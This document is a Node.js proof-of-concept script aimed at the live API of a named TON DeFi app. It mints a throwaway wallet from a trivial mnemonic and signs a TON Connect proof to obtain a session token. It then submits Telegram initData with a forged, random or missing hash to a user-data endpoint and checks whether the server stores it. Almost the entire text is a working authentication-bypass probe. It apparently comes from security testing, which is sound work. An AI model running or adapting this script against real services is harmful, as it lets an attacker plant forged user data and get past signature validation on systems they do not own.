import { mnemonicToPrivateKey, sign } from '@ton/crypto';
import { WalletContractV4 } from '@ton/ton';
import { beginCell, storeStateInit } from '@ton/core';
import crypto from 'crypto'; import fs from 'fs';
const DOMAIN='app.evaa.finance', api='https://api.evaa.space';
async function mkWallet(seed){const kp=await mnemonicToPrivateKey(Array(24).fill(seed));const w=WalletContractV4.create({workchain:0,publicKey:kp.publicKey});return{kp,addr:w.address,si:beginCell().store(storeStateInit(w.init)).endCell()};}
function msg({workchain,hash,domain,timestamp,payload}){const wc=Buffer.alloc(4);wc.writeInt32BE(workchain);const dl=Buffer.alloc(4);dl.writeUInt32LE(Buffer.from(domain).length);const ts=Buffer.alloc(8);ts.writeBigUInt64LE(BigInt(timestamp));const m=Buffer.concat([Buffer.from('ton-proof-item-v2/'),wc,Buffer.from(hash),dl,Buffer.from(domain),ts,Buffer.from(payload)]);return crypto.createHash('sha256').update(Buffer.concat([Buffer.from([0xff,0xff]),Buffer.from('ton-connect'),crypto.createHash('sha256').update(m).digest()])).digest();}
async function login(w){const {payload}=await (await fetch(`${api}/generate-payload`,{method:'POST'})).json();const ts=Math.floor(Date.now()/1000);const sig=sign(msg({workchain:w.addr.workChain,hash:w.addr.hash,domain:DOMAIN,timestamp:ts,payload}),w.kp.secretKey).toString('base64');const r=await fetch(`${api}/check-proof`,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({address:w.addr.toString({bounceable:true}),network:'-239',public_key:Buffer.from(w.kp.publicKey).toString('hex'),proof:{timestamp:ts,domain:{lengthBytes:Buffer.from(DOMAIN).length,value:DOMAIN},signature:sig,payload,state_init:w.si.toBoc().toString('base64')}})});return await r.json();}
const A=await mkWallet('abandon'); const a=A.addr.toString({bounceable:true}); const {token}=await login(A);
const H={'Authorization':'Bearer '+token};
async function save(body){const r=await fetch(`${api}/query/user/save_init_data/${a}`,{method:'POST',headers:{...H,'Content-Type':'application/x-www-form-urlencoded'},body});return r.status+' '+(await r.text()).slice(0,300);}
const good=fs.readFileSync('/tmp/evaa/initdata.txt','utf8');
console.log('forged-hash (wrong bot token) :', await save(good));
console.log('random hash                  :', await save(good.replace(/hash=[0-9a-f]+/,'hash='+'ab'.repeat(32))));
console.log('no hash                      :', await save(good.replace(/&hash=[0-9a-f]+/,'')));
console.log('hash of empty                :', await save('hash='+'ab'.repeat(32)));
console.log('\ncard after:', await (async()=>{const r=await fetch(`${api}/query/user/card/${a}`,{headers:H});return r.status+' '+(await r.text()).slice(0,300);})());
